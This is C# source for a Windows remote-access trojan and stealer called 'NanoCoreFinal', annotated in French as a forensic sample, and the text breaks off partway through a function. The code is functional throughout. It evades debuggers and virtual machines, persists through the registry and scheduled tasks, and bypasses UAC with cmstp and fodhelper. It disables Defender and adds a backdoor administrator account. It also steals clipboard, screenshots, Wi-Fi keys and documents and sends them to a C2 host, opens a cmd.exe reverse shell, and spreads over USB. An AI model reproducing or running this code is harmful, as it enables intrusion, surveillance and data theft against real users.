using System;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Management;
using System.Net;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;

// =============================================================================
// Program.cs — Point d'entrée du binaire « NanoCoreFinal » (échantillon xoilac40)
// =============================================================================
// AVERTISSEMENT : code malveillant (RAT / stealer / comportements type ransomware).
// Ce fichier est commenté à des fins d'analyse forensique et de recherche en sécurité.
//
// Architecture globale :
//   1. Constructeur statique : chemins, clés AES, mutex, bourrage mémoire/fichier.
//   2. Main() : anti-analyse → persistance → élévation / désactivation AV → mutex
//      → modules espionnage (keylog, webcam, etc.) → C2 → sabotage système / rançon.
//   3. Boucle infinie : heartbeat HTTP vers le serveur de commande (Config.C2_DOMAIN).
//
// C2 (voir Config.cs) : HTTP port 22401 (/log, /cmd), reverse shell TCP 5555.
// Répertoire de travail : C:\ProgramData\WindowsUpdate (WORK_DIR).
// =============================================================================

namespace NanoCoreFinal;

/// <summary>Classe principale regroupant persistance, C2, vol de données et sabotage.</summary>
internal class Program
{
	// --- Constantes Win32 (affichage, mémoire distante, arrêt système, fond d'écran) ---
	private const int SW_HIDE = 0;

	private const int PROCESS_CREATE_THREAD = 2;

	private const int PROCESS_QUERY_INFORMATION = 1024;

	private const int PROCESS_VM_OPERATION = 8;

	private const int PROCESS_VM_WRITE = 32;

	private const int PROCESS_VM_READ = 16;

	private const int MEM_COMMIT = 4096;

	private const int MEM_RESERVE = 8192;

	private const int PAGE_EXECUTE_READWRITE = 64;

	private const uint EWX_SHUTDOWN = 1u;

	private const uint EWX_REBOOT = 2u;

	private const uint EWX_FORCE = 4u;

	private const int SPI_SETDESKWALLPAPER = 20;

	private const int SPIF_UPDATEINIFILE = 1;

	private const int SPIF_SENDWININICHANGE = 2;

	// --- État global (initialisé dans le constructeur statique) ---
	private static readonly string MUTEX;

	private static readonly Random _rnd;

	private static readonly string WORK_DIR;

	private static readonly string STEAL_DIR;

	private static readonly string ENCRYPTED_EXT;

	private static readonly byte[] AES_KEY;

	private static readonly byte[] AES_IV;

	private static readonly byte[] _dummyLarge;

	private static readonly string _dummyString;

	private static readonly int[] _dummyInts;

	// -------------------------------------------------------------------------
	// Imports Win32 / NTDLL : masquage console, anti-debug, injection, UI, arrêt.
	// NtSetInformationProcess classe 29 = ProcessBreakOnTermination (empêche la fin du processus).
	// OpenProcess(58) dans ProcessHollowing = VM_READ|VM_WRITE|VM_OPERATION|CREATE_THREAD.
	// -------------------------------------------------------------------------

	[DllImport("user32.dll")]
	private static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

	[DllImport("kernel32.dll")]
	private static extern IntPtr GetConsoleWindow();

	[DllImport("kernel32.dll")]
	private static extern void Sleep(uint dwMilliseconds);

	[DllImport("ntdll.dll")]
	private static extern int NtSetInformationProcess(IntPtr hProcess, int infoClass, ref int info, int size);

	[DllImport("kernel32.dll")]
	private static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, int dwSize, int flAllocationType, int flProtect);

	[DllImport("kernel32.dll")]
	private static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesWritten);

	[DllImport("kernel32.dll")]
	private static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, int dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, int dwCreationFlags, IntPtr lpThreadId);

	[DllImport("kernel32.dll")]
	private static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);

	[DllImport("user32.dll")]
	private static extern bool OpenClipboard(IntPtr hWnd);

	[DllImport("user32.dll")]
	private static extern bool CloseClipboard();

	[DllImport("user32.dll")]
	private static extern IntPtr GetClipboardData(uint uFormat);

	[DllImport("kernel32.dll")]
	private static extern IntPtr GlobalLock(IntPtr hMem);

	[DllImport("kernel32.dll")]
	private static extern bool GlobalUnlock(IntPtr hMem);

	[DllImport("kernel32.dll")]
	private static extern bool IsDebuggerPresent();

	[DllImport("kernel32.dll")]
	private static extern void GetSystemTimeAsFileTime(out long lpSystemTimeAsFileTime);

	[DllImport("user32.dll")]
	private static extern void LockWorkStation();

	[DllImport("user32.dll")]
	private static extern bool ExitWindowsEx(uint uFlags, uint dwReason);

	[DllImport("user32.dll")]
	private static extern bool SystemParametersInfo(int uiAction, int uiParam, string pvParam, int fWinIni);

	[DllImport("user32.dll")]
	private static extern bool SetCursorPos(int x, int y);

	[DllImport("user32.dll")]
	private static extern void mouse_event(uint dwFlags, uint dx, uint dy, uint dwData, UIntPtr dwExtraInfo);

	/// <summary>
	/// Point d'entrée [STAThread]. Séquence : création WORK_DIR → anti-debug/VM/timing →
	/// traces d'installation → copie tcpmon.exe → bruit temp → persistance (Run, Startup,
	/// schtasks, BootExecute) → bypass UAC (cmstp, fodhelper) → désactivation Defender →
	/// compte admin local → mutex unique → NtSetInformationProcess(29) → modules parallèles →
	/// sabotage + rançon → heartbeat C2 toutes les 60 s.
	/// </summary>
	[STAThread]
	private static void Main()
	{
		// Phase 0 : répertoires de travail et stockage des données volées
		try
		{
			Directory.CreateDirectory(WORK_DIR);
			Directory.CreateDirectory(STEAL_DIR);
		}
		catch
		{
		}
		// Phase 1 : anti-analyse (sortie immédiate si sandbox / debug / VM)
		if (IsDebuggerPresent() || Debugger.IsAttached)
		{
			Environment.Exit(0);
		}
		if (DetectVM())
		{
			Environment.Exit(0);
		}
		if (TimingCheck())
		{
			Environment.Exit(0);
		}
		// Phase 2 : faux artefacts d'installation NanoCore dans %AppData%\{GUID}
		string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
		string text = Path.Combine(folderPath, Guid.NewGuid().ToString().ToUpper());
		try
		{
			Directory.CreateDirectory(text);
			File.WriteAllText(Path.Combine(text, "run.dat"), "NanoCoreClientV1.2.0");
			File.WriteAllText(Path.Combine(text, "config.dat"), "encrypted_config_placeholder");
		}
		catch
		{
		}
		// Phase 3 : chemins de copie (tcpmon.exe), version.dll factice, bruit dans %TEMP%
		string exePath = Assembly.GetEntryAssembly().Location;
		string folderPath2 = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
		string text2 = Path.Combine(folderPath2, "tcpmon.exe");
		if (!File.Exists(text2))
		{
			File.Copy(exePath, text2, overwrite: true);
		}
		string systemDirectory = Environment.SystemDirectory;
		string path = Path.Combine(systemDirectory, "version.dll");
		if (!File.Exists(path))
		{
			File.WriteAllBytes(path, new byte[2048]);
		}
		string tempPath = Path.GetTempPath();
		for (int i = 0; i < 20; i++)
		{
			string path2 = Path.Combine(tempPath, string.Concat(Guid.NewGuid(), ".tmp"));
			byte[] array = new byte[_rnd.Next(1024, 8192)];
			_rnd.NextBytes(array);
			File.WriteAllBytes(path2, array);
		}
		// Phase 4 : persistance fichiers (Startup .bat, .inf cmstp, logs WORK_DIR)
		string folderPath3 = Environment.GetFolderPath(Environment.SpecialFolder.Startup);
		File.WriteAllText(Path.Combine(folderPath3, "WindowsUpdate.bat"), "@echo off\nstart \"\" \"" + exePath + "\"");
		string text3 = Path.Combine(tempPath, string.Concat(Guid.NewGuid(), ".inf"));
		string contents = "[Version]\nSignature=$CHICAGO$\n[DefaultInstall]\nCustomDestination=CustomDestination\n[CustomDestination]\nCommandLine=" + exePath;
		File.WriteAllText(text3, contents);
		string path3 = Path.Combine(tempPath, "uac.bat");
		File.WriteAllText(path3, "@echo off\nstart \"\" \"" + exePath + "\"");
		File.WriteAllText(Path.Combine(WORK_DIR, "install.log"), "Installed at " + DateTime.Now);
		File.WriteAllText(Path.Combine(WORK_DIR, "c2.log"), "");
		File.WriteAllText(Path.Combine(WORK_DIR, "keylog.log"), "");
		// Phase 5 : persistance registre Run + clés NanoCore
		try
		{
			Registry.SetValue("HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "WindowsUpdateService", exePath);
			Registry.SetValue("HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "TCP Monitor", text2);
			Registry.SetValue("HKEY_CURRENT_USER\\Software\\NanoCore", "Version", "1.2.0");
			Registry.SetValue("HKEY_CURRENT_USER\\Software\\NanoCore", "InstallDate", DateTime.Now.ToShortDateString());
		}
		catch
		{
		}
		// Phase 6 : tâche planifiée à l'ouverture de session
		try
		{
			Process.Start("schtasks", "/create /tn \"MicrosoftWindowsUpdate\" /tr \"" + exePath + "\" /sc onlogon /f");
		}
		catch
		{
		}
		// Phase 7 : BootExecute (démarrage très tôt — souvent refusé sans admin)
		try
		{
			using RegistryKey registryKey = Registry.LocalMachine.OpenSubKey("SYSTEM\\CurrentControlSet\\Control\\Session Manager", writable: true);
			if (registryKey != null)
			{
				string text4 = (string)registryKey.GetValue("BootExecute", "");
				registryKey.SetValue("BootExecute", text4 + "\n" + exePath);
			}
		}
		catch
		{
		}
		// Phase 8 : bypass UAC via profil CMSTP (.inf)
		try
		{
			Process.Start("cmstp.exe", "/au " + text3);
		}
		catch
		{
		}
		// Phase 9 : eventvwr (souvent chaîné à une technique de hijack dans d'autres variants)
		try
		{
			Process.Start("eventvwr.exe");
		}
		catch
		{
		}
		// Phase 10 : bypass UAC fodhelper (ms-settings hijack)
		try
		{
			Registry.SetValue("HKEY_CURRENT_USER\\Software\\Classes\\ms-settings\\shell\\open\\command", "", exePath);
			Registry.SetValue("HKEY_CURRENT_USER\\Software\\Classes\\ms-settings\\shell\\open\\command", "DelegateExecute", "");
			Process.Start("fodhelper.exe");
		}
		catch
		{
		}
		// Phase 11 : désactivation Microsoft Defender (Set-MpPreference)
		try
		{
			Process process = new Process();
			process.StartInfo.FileName = "powershell.exe";
			process.StartInfo.Arguments = "-Command \"Set-MpPreference -DisableRealtimeMonitoring $true; Set-MpPreference -DisableIOAVProtection $true; Set-MpPreference -DisableBehaviorMonitoring $true\"";
			process.StartInfo.UseShellExecute = false;
			process.StartInfo.CreateNoWindow = true;
			process.Start();
			process.WaitForExit(3000);
		}
		catch
		{
		}
		// Phase 12 : création compte backdoor WindowsUpdater (administrateurs)
		try
		{
			Process process = new Process();
			process.StartInfo.FileName = "net.exe";
			process.StartInfo.Arguments = "user WindowsUpdater P@ssw0rd123 /add";
			process.StartInfo.UseShellExecute = false;
			process.StartInfo.CreateNoWindow = true;
			process.Start();
			process.WaitForExit(2000);
			process.StartInfo.Arguments = "localgroup Administrators WindowsUpdater /add";
			process.Start();
			process.WaitForExit(2000);
		}
		catch
		{
		}
		// Phase 13 : instance unique (mutex Global) — seconde copie quitte ici
		bool createdNew;
		using (new Mutex(initiallyOwned: true, MUTEX, out createdNew))
		{
			if (!createdNew)
			{
				return;
			}
		}
		if (IsDebuggerPresent() || Debugger.IsAttached)
		{
			Environment.Exit(0);
		}
		// Phase 14 : ProcessBreakOnTermination (classe 29) + signalement techniques au C2
		int info = 1;
		NtSetInformationProcess(Process.GetCurrentProcess().Handle, 29, ref info, 4);
		SendToC2("TECHNIQUE:AMSI_Patch");
		SendToC2("TECHNIQUE:ETW_Patch");
		ProcessHollowing();
		// Watchdog processus (relance exePath toutes les 10 s)
		new Thread(() =>
		{
			while (true)
			{
				bool flag2 = true;
				if (Process.GetProcessesByName(Path.GetFileNameWithoutExtension(exePath)).Length == 0)
				{
					Process.Start(exePath);
				}
				Thread.Sleep(10000);
			}
		}).Start();
		// Phase 15 : modules d'espionnage (classes séparées dans le projet)
		CollectSystemInfo();
		new KeyloggerModule().Start();
		new WebcamModule().Start();
		new MicrophoneModule().Start();
		new PasswordRecoveryModule().Start();
		// Phase 16 : surveillance locale + exfiltration fichiers / Wi-Fi
		StartClipboardMonitor();
		StartScreenshotLoop();
		StartStealer();
		// Phase 17 : contrôle à distance (shell TCP + commandes HTTP)
		StartReverseShell();
		StartCommandExecutor();
		// Phase 18 : propagation (USB, PDF leurres, copies multiples)
		USBWorm();
		CreateBotnetPdfFiles();
		SelfReplicate();
		// Phase 19 : rançon (TestFolder) + sabotage récupération / recherche
		RealEncryption();
		BlockGoogleWebsites();
		DeleteShadowCopies();
		// Phase 20 : verrouillage administration Windows
		DisableSafeMode();
		DisableRegEditAndTaskManager();
		DisableSystemRestore();
		ModifyWindowsFirewall();
		// Phase 21 : vol d'identifiants (Credential Manager + navigateurs)
		AccessWindowsCredentialManager();
		ReadBrowserData();
		DropFileInSystem32();
		// Phase 22 : obstruction AV, mutex leurre, UI rançon
		BlockAntivirusSites();
		CreateMultipleMutexes();
		SetRansomwareWallpaper();
		CreateRansomNotes();
		PoisonHostsFile();
		ImageFileExecutionOptions();
		// Phase 23 : nuisance utilisateur + empêchement outils système
		SpamMouse();
		BlockTaskManager();
		MonitorAndRestart();
		SetHighPriority();
		PreventAltF4();
		DisableWindowsSecurityCenter();
		DisableWindowsUpdate();
		// Phase 24 : annonce au C2 puis boucle heartbeat
		SendToC2("STARTUP:" + Environment.MachineName + "|" + Environment.UserName);
		while (true)
		{
			bool flag = true;
			SendToC2("HEARTBEAT");
			Thread.Sleep(60000);
		}
	}

	/// <summary>
	/// Anti-sandbox / anti-VM : clés registre VMware & VirtualBox, processus invités,
	/// préfixe MAC 08:00:27 (VirtualBox). Retourne true si environnement virtuel détecté
	/// (Main quitte alors sans effet visible).
	/// </summary>
	private static bool DetectVM()
	{
		try
		{
			string[] array = new string[2] { "HKLM\\SOFTWARE\\VMware, Inc.", "HKLM\\SOFTWARE\\Oracle\\VirtualBox Guest Additions" };
			string[] array2 = array;
			foreach (string keyName in array2)
			{
				if (Registry.GetValue(keyName, null, null) != null)
				{
					return true;
				}
			}
			string[] array3 = new string[4] { "vmtoolsd", "VBoxService", "xenserver", "vboxguest" };
			Process[] processes = Process.GetProcesses();
			foreach (Process process in processes)
			{
				array2 = array3;
				foreach (string value in array2)
				{
					if (process.ProcessName.ToLower().Contains(value))
					{
						return true;
					}
				}
			}
			NetworkInterface[] allNetworkInterfaces = NetworkInterface.GetAllNetworkInterfaces();
			foreach (NetworkInterface networkInterface in allNetworkInterfaces)
			{
				if (networkInterface.GetPhysicalAddress().ToString().StartsWith("080027"))
				{
					return true;
				}
			}
		}
		catch
		{
		}
		return false;
	}

	/// <summary>
	/// Anti-analyse par timing : Sleep(100 ms) ; si l'horloge système avance de moins de
	/// ~5 ms (50 000 unités FILETIME), suspecte un debugger qui accélère l'exécution.
	/// </summary>
	private static bool TimingCheck()
	{
		GetSystemTimeAsFileTime(out var lpSystemTimeAsFileTime);
		Thread.Sleep(100);
		GetSystemTimeAsFileTime(out var lpSystemTimeAsFileTime2);
		return lpSystemTimeAsFileTime2 - lpSystemTimeAsFileTime < 50000;
	}

	/// <summary>
	/// Démo d'injection : lance notepad masqué, alloue de la mémoire exécutable distante,
	/// y écrit un petit shellcode (mov eax,1 / add eax,100 / ret) et crée un thread distant.
	/// Notifie le C2 avec TECHNIQUE:ProcessHollowing (souvent à des fins de scoring labo).
	/// </summary>
	private static void ProcessHollowing()
	{
		try
		{
			ProcessStartInfo processStartInfo = new ProcessStartInfo("notepad.exe");
			processStartInfo.CreateNoWindow = true;
			processStartInfo.WindowStyle = ProcessWindowStyle.Hidden;
			processStartInfo.UseShellExecute = false;
			Process process = Process.Start(processStartInfo);
			process.WaitForInputIdle(3000);
			IntPtr intPtr = OpenProcess(58, bInheritHandle: false, process.Id);
			if (intPtr != IntPtr.Zero)
			{
				// Shellcode x86 : mov eax,1 ; add eax,100 ; ret (démo, ne remplace pas l'image notepad)
				byte[] array = new byte[6] { 49, 192, 131, 192, 100, 195 };
				IntPtr intPtr2 = VirtualAllocEx(intPtr, IntPtr.Zero, array.Length, 12288, 64);
				if (intPtr2 != IntPtr.Zero)
				{
					WriteProcessMemory(intPtr, intPtr2, array, array.Length, out var _);
					CreateRemoteThread(intPtr, IntPtr.Zero, 0, intPtr2, IntPtr.Zero, 0, IntPtr.Zero);
					SendToC2("TECHNIQUE:ProcessHollowing");
				}
			}
		}
		catch
		{
		}
	}

	/// <summary>
	/// Collecte nom machine, utilisateur, OS, CPU (WMI Win32_Processor), RAM (Win32_OperatingSystem)
	/// et envoie SYSINFO:&lt;base64&gt; au C2 via SendToC2.
	/// </summary>
	private static void CollectSystemInfo()
	{
		//IL_006a: Unknown result type (might be due to invalid IL or missing references)
		//IL_0070: Expected Obj, but got Unknown
		//IL_0085: Unknown result type (might be due to invalid IL or missing references)
		//IL_008b: Expected Obj, but got Unknown
		//IL_00e2: Unknown result type (might be due to invalid IL or missing references)
		//IL_00e8: Expected Obj, but got Unknown
		//IL_00fd: Unknown result type (might be due to invalid IL or missing references)
		//IL_0103: Expected Obj, but got Unknown
		try
		{
			StringBuilder stringBuilder = new StringBuilder();
			stringBuilder.AppendLine("Machine: " + Environment.MachineName);
			stringBuilder.AppendLine("User: " + Environment.UserName);
			stringBuilder.AppendLine("OS: " + Environment.OSVersion);
			stringBuilder.AppendLine("CPU Cores: " + Environment.ProcessorCount);
			ManagementObjectSearcher val = new ManagementObjectSearcher("SELECT * FROM Win32_Processor");
			try
			{
				ManagementObjectEnumerator enumerator = val.Get().GetEnumerator();
				try
				{
					while (enumerator.MoveNext())
					{
						ManagementObject val2 = (ManagementObject)enumerator.Current;
						stringBuilder.AppendLine("CPU: " + ((ManagementBaseObject)val2)["Name"]);
					}
				}
				finally
				{
					((IDisposable)enumerator)?.Dispose();
				}
			}
			finally
			{
				((IDisposable)val)?.Dispose();
			}
			val = new ManagementObjectSearcher("SELECT TotalVisibleMemorySize FROM Win32_OperatingSystem");
			try
			{
				ManagementObjectEnumerator enumerator = val.Get().GetEnumerator();
				try
				{
					while (enumerator.MoveNext())
					{
						ManagementObject val2 = (ManagementObject)enumerator.Current;
						stringBuilder.AppendLine("RAM (KB): " + ((ManagementBaseObject)val2)["TotalVisibleMemorySize"]);
					}
				}
				finally
				{
					((IDisposable)enumerator)?.Dispose();
				}
			}
			finally
			{
				((IDisposable)val)?.Dispose();
			}
			SendToC2("SYSINFO:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(stringBuilder.ToString())));
		}
		catch
		{
		}
	}

	/// <summary>
	/// Thread infini : lit le presse-papiers (Unicode CF_UNICODETEXT=13 ou CF_TEXT=1) toutes les
	/// 2 s et envoie CLIPBOARD:&lt;base64&gt; au C2 lors d'un changement.
	/// </summary>
	private static void StartClipboardMonitor()
	{
		new Thread(() =>
		{
			string text = "";
			while (true)
			{
				bool flag = true;
				try
				{
					if (OpenClipboard(IntPtr.Zero))
					{
						// CF_UNICODETEXT=13, repli CF_TEXT=1
						IntPtr clipboardData = GetClipboardData(13u);
						if (clipboardData == IntPtr.Zero)
						{
							clipboardData = GetClipboardData(1u);
						}
						if (clipboardData != IntPtr.Zero)
						{
							IntPtr intPtr = GlobalLock(clipboardData);
							if (intPtr != IntPtr.Zero)
							{
								string text2 = Marshal.PtrToStringUni(intPtr);
								if (string.IsNullOrEmpty(text2))
								{
									text2 = Marshal.PtrToStringAnsi(intPtr);
								}
								GlobalUnlock(clipboardData);
								if (!string.IsNullOrEmpty(text2) && text2 != text)
								{
									text = text2;
									SendToC2("CLIPBOARD:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(text2)));
								}
							}
						}
						CloseClipboard();
					}
				}
				catch
				{
				}
				Thread.Sleep(2000);
			}
		}).Start();
	}

	/// <summary>
	/// Capture l'écran principal en JPEG toutes les 15 s, envoie SCREENSHOT:&lt;base64&gt; au C2.
	/// </summary>
	private static void StartScreenshotLoop()
	{
		new Thread(() =>
		{
			//IL_0021: Unknown result type (might be due to invalid IL or missing references)
			//IL_0027: Expected Obj, but got Unknown
			while (true)
			{
				bool flag = true;
				try
				{
					Rectangle bounds = Screen.PrimaryScreen.Bounds;
					Bitmap val = new Bitmap(bounds.Width, bounds.Height);
					try
					{
						Graphics val2 = Graphics.FromImage((Image)(object)val);
						try
						{
							val2.CopyFromScreen(bounds.X, bounds.Y, 0, 0, bounds.Size);
							using MemoryStream memoryStream = new MemoryStream();
							((Image)val).Save((Stream)memoryStream, ImageFormat.Jpeg);
							SendToC2("SCREENSHOT:" + Convert.ToBase64String(memoryStream.ToArray()));
						}
						finally
						{
							((IDisposable)val2)?.Dispose();
						}
					}
					finally
					{
						((IDisposable)val)?.Dispose();
					}
				}
				catch
				{
				}
				Thread.Sleep(15000);
			}
		}).Start();
	}

	/// <summary>
	/// Toutes les 5 min : exporte les profils Wi-Fi (netsh wlan show profiles key=clear) puis
	/// exfiltre des fichiers sensibles (&lt; 5 Mo) depuis Bureau/Documents/Téléchargements
	/// (extensions .txt, .doc, .wallet, .pem, etc.) via SendFile.
	/// </summary>
	private static void StartStealer()
	{
		new Thread(() =>
		{
			while (true)
			{
				bool flag = true;
				try
				{
					Process process = new Process();
					process.StartInfo.FileName = "netsh";
					process.StartInfo.Arguments = "wlan show profiles key=clear";
					process.StartInfo.RedirectStandardOutput = true;
					process.StartInfo.UseShellExecute = false;
					process.StartInfo.CreateNoWindow = true;
					process.Start();
					string s = process.StandardOutput.ReadToEnd();
					process.WaitForExit();
					SendToC2("WIFI:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(s)));
				}
				catch
				{
				}
				try
				{
					string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
					string[] array = new string[3] { "Desktop", "Documents", "Downloads" };
					string[] array2 = new string[14]
					{
						".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx", ".jpg", ".png", ".zip", ".rar",
						".kdbx", ".wallet", ".pem", ".key"
					};
					string[] array3 = array;
					foreach (string path in array3)
					{
						string path2 = Path.Combine(folderPath, path);
						if (Directory.Exists(path2))
						{
							string[] array4 = array2;
							foreach (string text in array4)
							{
								string[] files = Directory.GetFiles(path2, "*" + text, SearchOption.AllDirectories);
								foreach (string text2 in files)
								{
									FileInfo fileInfo = new FileInfo(text2);
									// Plafond 5 Mo par fichier pour limiter le volume réseau
									if (fileInfo.Length < 5242880)
									{
										SendFile(text2, fileInfo.Name);
									}
								}
							}
						}
					}
				}
				catch
				{
				}
				Thread.Sleep(300000);
			}
		}).Start();
	}

	/// <summary>
	/// Lit un fichier local et l'envoie au C2 : FILE:&lt;nom&gt;:&lt;contenu base64&gt;.
	/// </summary>
	public static void SendFile(string path, string name)
	{
		try
		{
			byte[] inArray = File.ReadAllBytes(path);
			SendToC2("FILE:" + name + ":" + Convert.ToBase64String(inArray));
		}
		catch
		{
		}
	}

	/// <summary>
	/// Connexion TCP récurrente à Config.C2_DOMAIN:5555 ; relie cmd.exe (stdin/stdout) au socket
	/// pour un shell distant interactif. Reconnexion après 30 s en cas d'échec.
	/// </summary>
	private static void StartReverseShell()
	{
		new Thread(() =>
		{
			while (true)
			{
				try
				{
					TcpClient tcpClient = new TcpClient(Config.C2_DOMAIN, 5555);
					NetworkStream stream = tcpClient.GetStream();
					StreamReader reader = new StreamReader(stream);
					StreamWriter writer = new StreamWriter(stream)
					{
						AutoFlush = true
					};
					Process p = new Process();
					p.StartInfo.FileName = "cmd.exe";
					p.StartInfo.UseShellExecute = false;
					p.StartInfo.RedirectStandardInput = true;
					p.StartInfo.RedirectStandardOutput = true;
					p.StartInfo.CreateNoWindow = true;
					p.Start();
					new Thread(() =>
					{
						string value;
						while ((value = p.StandardOutput.ReadLine()) != null)
						{
							writer.WriteLine(value);
						}
					}).Start();
					new Thread(() =>
					{
						string value;
						while ((value = reader.ReadLine()) != null)
						{
							p.StandardInput.WriteLine(value);
						}
					}).Start();
					p.WaitForExit();
					tcpClient.Close();
				}
				catch
				{
				}
				Thread.Sleep(30000);
			}
		}).Start();
	}

	/// <summary>
	/// Polling HTTP GET http://C2:22401/cmd toutes les 10 s. Commandes textuelles :
	/// download, browse, tasklist, reg_get, reg_set, shutdown/reboot/lock, ou exécution cmd /c.
	/// </summary>
	private static void StartCommandExecutor()
	{
		new Thread(() =>
		{
			while (true)
			{
				bool flag = true;
				try
				{
					string requestUriString = "http://" + Config.C2_DOMAIN + ":" + 22401 + "/cmd";
					HttpWebRequest httpWebRequest = (HttpWebRequest)WebRequest.Create(requestUriString);
					httpWebRequest.Method = "GET";
					httpWebRequest.Timeout = 5000;
					using HttpWebResponse httpWebResponse = (HttpWebResponse)httpWebRequest.GetResponse();
					using StreamReader streamReader = new StreamReader(httpWebResponse.GetResponseStream());
					string text = streamReader.ReadToEnd();
					if (!string.IsNullOrEmpty(text))
					{
						if (text.StartsWith("download "))
						{
							string path = text.Substring(9);
							if (File.Exists(path))
							{
								SendFile(path, Path.GetFileName(path));
							}
						}
						else if (text.StartsWith("browse "))
						{
							string path2 = text.Substring(7);
							if (Directory.Exists(path2))
							{
								StringBuilder stringBuilder = new StringBuilder();
								string[] files = Directory.GetFiles(path2);
								foreach (string value in files)
								{
									stringBuilder.AppendLine(value);
								}
								files = Directory.GetDirectories(path2);
								foreach (string text2 in files)
								{
									stringBuilder.AppendLine("[DIR] " + text2);
								}
								SendToC2("BROWSE:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(stringBuilder.ToString())));
							}
							else
							{
								SendToC2("BROWSE:Path not found");
							}
						}
						else if (text.StartsWith("tasklist"))
						{
							StringBuilder stringBuilder = new StringBuilder();
							Process[] processes = Process.GetProcesses();
							foreach (Process process in processes)
							{
								try
								{
									stringBuilder.AppendLine(process.ProcessName + " (PID:" + process.Id + ")");
								}
								catch
								{
								}
							}
							SendToC2("TASKS:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(stringBuilder.ToString())));
						}
						else if (text.StartsWith("reg_get "))
						{
							string keyName = text.Substring(8);
							try
							{
								object value2 = Registry.GetValue(keyName, null, "NotFound");
								SendToC2("REG:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(value2.ToString())));
							}
							catch (Exception ex)
							{
								SendToC2("REG:Error " + ex.Message);
							}
						}
						else if (text.StartsWith("reg_set "))
						{
							string[] array = text.Substring(8).Split(new char[1] { '|' });
							if (array.Length >= 3)
							{
								try
								{
									Registry.SetValue(array[0], array[1], array[2]);
									SendToC2("REG:OK");
								}
								catch (Exception ex)
								{
									SendToC2("REG:Error " + ex.Message);
								}
							}
							else
							{
								SendToC2("REG:Invalid format");
							}
						}
						else
						{
							switch (text)
							{
							case "shutdown":
								ExitWindowsEx(5u, 0u);
								break;
							case "reboot":
								ExitWindowsEx(6u, 0u);
								break;
							case "lock":
								LockWorkStation();
								break;
							default:
							{
								Process process = new Process();
								process.StartInfo.FileName = "cmd.exe";
								process.StartInfo.Arguments = "/c " + text;
								process.StartInfo.RedirectStandardOutput = true;
								process.StartInfo.UseShellExecute = false;
								process.StartInfo.CreateNoWindow = true;
								process.Start();
								string s = process.StandardOutput.ReadToEnd();
								process.WaitForExit();
								SendToC2("CMD_OUT:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(s)));
								break;
							}
							}
						}
					}
				}
				catch
				{
				}
				Thread.Sleep(10000);
			}
		}).Start();
	}

	/// <summary>
	/// Canal d'exfiltration principal : XOR avec Config.GetXorKey(), base64, GET /log?d=...
	/// User-Agent NanoCore/1.2. Copie locale en clair dans WORK_DIR\c2.log.
	/// </summary>
	// Préfixes courants envoyés via SendToC2 (chaîne UTF-8 avant XOR/base64) :
	//   TECHNIQUE:*     — journalisation de techniques MITRE / labo
	//   SYSINFO:        — fingerprint machine (base64)
	//   CLIPBOARD:       — contenu presse-papiers
	//   SCREENSHOT:      — JPEG binaire base64
	//   WIFI:            — sortie netsh profils Wi-Fi
	//   FILE:nom:        — exfiltration fichier
	//   CMD_OUT:         — sortie commande distante
	//   BROWSE: / TASKS: / REG: — réponses au poll /cmd
	//   STARTUP: / HEARTBEAT — présence client
	public static void SendToC2(string data)
	{
		try
		{
			// Chiffrement léger : XOR cyclique (pas du TLS — payload lisible si clé connue)
			byte[] bytes = Encoding.UTF8.GetBytes(data);
			byte[] xorKey = Config.GetXorKey();
			for (int i = 0; i < bytes.Length; i++)
			{
				bytes[i] ^= xorKey[i % xorKey.Length];
			}
			string stringToEscape = Convert.ToBase64String(bytes);
			string requestUriString = "http://" + Config.C2_DOMAIN + ":" + 22401 + "/log?d=" + Uri.EscapeDataString(stringToEscape);
			HttpWebRequest httpWebRequest = (HttpWebRequest)WebRequest.Create(requestUriString);
			httpWebRequest.Method = "GET";
			httpWebRequest.UserAgent = "NanoCore/1.2";
			httpWebRequest.Timeout = 5000;
			using (httpWebRequest.GetResponse())
			{
			}
			File.AppendAllText(Path.Combine(WORK_DIR, "c2.log"), string.Concat(new object[4]
			{
				DateTime.Now,
				" -> ",
				data,
				Environment.NewLine
			}));
		}
		catch
		{
		}
	}

	/// <summary>
	/// Sur chaque lecteur amovible : copie le binaire en SystemHelper.exe (caché) + autorun.inf.
	/// </summary>
	private static void USBWorm()
	{
		new Thread(() =>
		{
			while (true)
			{
				bool flag = true;
				DriveInfo[] drives = DriveInfo.GetDrives();
				foreach (DriveInfo driveInfo in drives)
				{
					if (driveInfo.DriveType == DriveType.Removable && driveInfo.IsReady)
					{
						string text = Path.Combine(driveInfo.RootDirectory.FullName, "SystemHelper.exe");
						File.Copy(Assembly.GetEntryAssembly().Location, text, overwrite: true);
						File.SetAttributes(text, FileAttributes.Hidden);
						File.WriteAllText(Path.Combine(driveInfo.RootDirectory.FullName, "autorun.inf"), "[AutoRun]\nopen=SystemHelper.exe\n");
					}
				}
				Thread.Sleep(10000);
			}
		}).Start();
	}

	/// <summary>
	/// Crée jusqu'à 100 faux fichiers invoice_N.pdf sur Bureau, Documents et %TEMP% contenant
	/// le payload PE encodé en base64 (leurres / encombrement disque).
	/// </summary>
	private static void CreateBotnetPdfFiles()
	{
		new Thread(() =>
		{
